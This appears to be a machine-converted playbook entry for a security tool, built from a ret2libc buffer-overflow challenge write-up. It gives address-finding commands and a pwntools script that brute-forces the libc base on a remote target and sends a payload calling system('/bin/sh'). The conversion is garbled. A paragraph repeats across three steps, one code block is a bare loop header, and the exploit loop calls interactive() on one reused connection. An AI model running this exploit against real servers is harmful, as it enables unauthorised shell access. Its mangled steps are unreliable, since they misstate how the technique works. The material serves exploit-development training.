---
id: challenge-ret2lib-dce130
name: Ret2lib
description: The essence of Ret2Libc is to redirect the execution flow of a vulnerable program to a function within a shared library (e.g., system, execve, strcpy) instead of executing attacker-supplied shellcode on the stack. The attacker crafts a payload that modifies the return address on the stack to point to the desired library function, while also arranging for any necessary arguments to be correctly set up according to the calling convention.
category: pwn
triggers: [ret2lib, buffer_overflow, unknown]
tools: [python, pwntools, gdb, strings, file]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-08334d03a924
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2lib

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-08334d03a924.json` (`TECH-8C5530438D6CB49D`)
**Source validation:** `imported`

## When to use

- Ret2lib
- buffer_overflow
- Unknown

## Steps

### 1. Finding the addresses

Supposing that the libc used is the one from current machine you can find where it'll be loaded in memory with: {% code overflow="wrap" %} If you want to check if the ASLR is changing the address of libc you can do: Knowing the libc used it's also possible to find the offset to the system function with: Knowing the libc used it's also possible to find the offset to the string /bin/sh function with:

```bash
ldd /path/to/executable | grep libc.so.6 #Address (if ASLR, then this change every time)
```

### 2. Finding the addresses (command 2)

Supposing that the libc used is the one from current machine you can find where it'll be loaded in memory with: {% code overflow="wrap" %} If you want to check if the ASLR is changing the address of libc you can do: Knowing the libc used it's also possible to find the offset to the system function with: Knowing the libc used it's also possible to find the offset to the string /bin/sh function with:

```bash
for i in `seq 0 20`; do ldd ./ | grep libc; done
```

### 3. Finding the addresses (command 3)

Supposing that the libc used is the one from current machine you can find where it'll be loaded in memory with: {% code overflow="wrap" %} If you want to check if the ASLR is changing the address of libc you can do: Knowing the libc used it's also possible to find the offset to the system function with: Knowing the libc used it's also possible to find the offset to the string /bin/sh function with:

```bash
readelf -s /lib/i386-linux-gnu/libc.so.6 | grep system
```

### 4. Using gdb-peda / GEF

Knowing the libc used, It's also possible to use Peda or GEF to get address of system function, of exit function and of the string /bin/sh :

```bash
p system
p exit
find "/bin/sh"
```

### 5. Bypassing ASLR in 32 bits

These brute-forcing attacks are only useful for 32bit systems. If the exploit is local, you can try to brute-force the base address of libc (useful for 32bit systems): If attacking a remote server, you could try to burte-force the address of the libc function usleep, passing as argument 10 (for example). If at some point the server takes 10s extra to respond, you found the address of this function.

```python
for off in range(0xb7000000, 0xb8000000, 0x1000):
```

### 6. x86 Ret2lib Code Example

In this example ASLR brute-force is integrated in the code and the vulnerable binary is loated in a remote server:

```python
from pwn import *

c = remote('{target_ip}',20002)
c.recvline()

for off in range(0xb7000000, 0xb8000000, 0x1000):
    p = ""
    p += p32(off + 0x0003cb20) #system
    p += "CCCC" #GARBAGE, could be address of exit()
    p += p32(off + 0x001388da) #/bin/sh
    payload = 'A'*0x20010 + p
    c.send(payload)
    c.interactive()
```

### 7. Using gdb-peda / GEF

Knowing the libc used, It's also possible to use Peda or GEF to get address of system function, of exit function and of the string /bin/sh :

**Expected:** p system p exit find "/bin/sh"

## Placeholders to review

`ASLR`, `CCCC`, `GARBAGE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
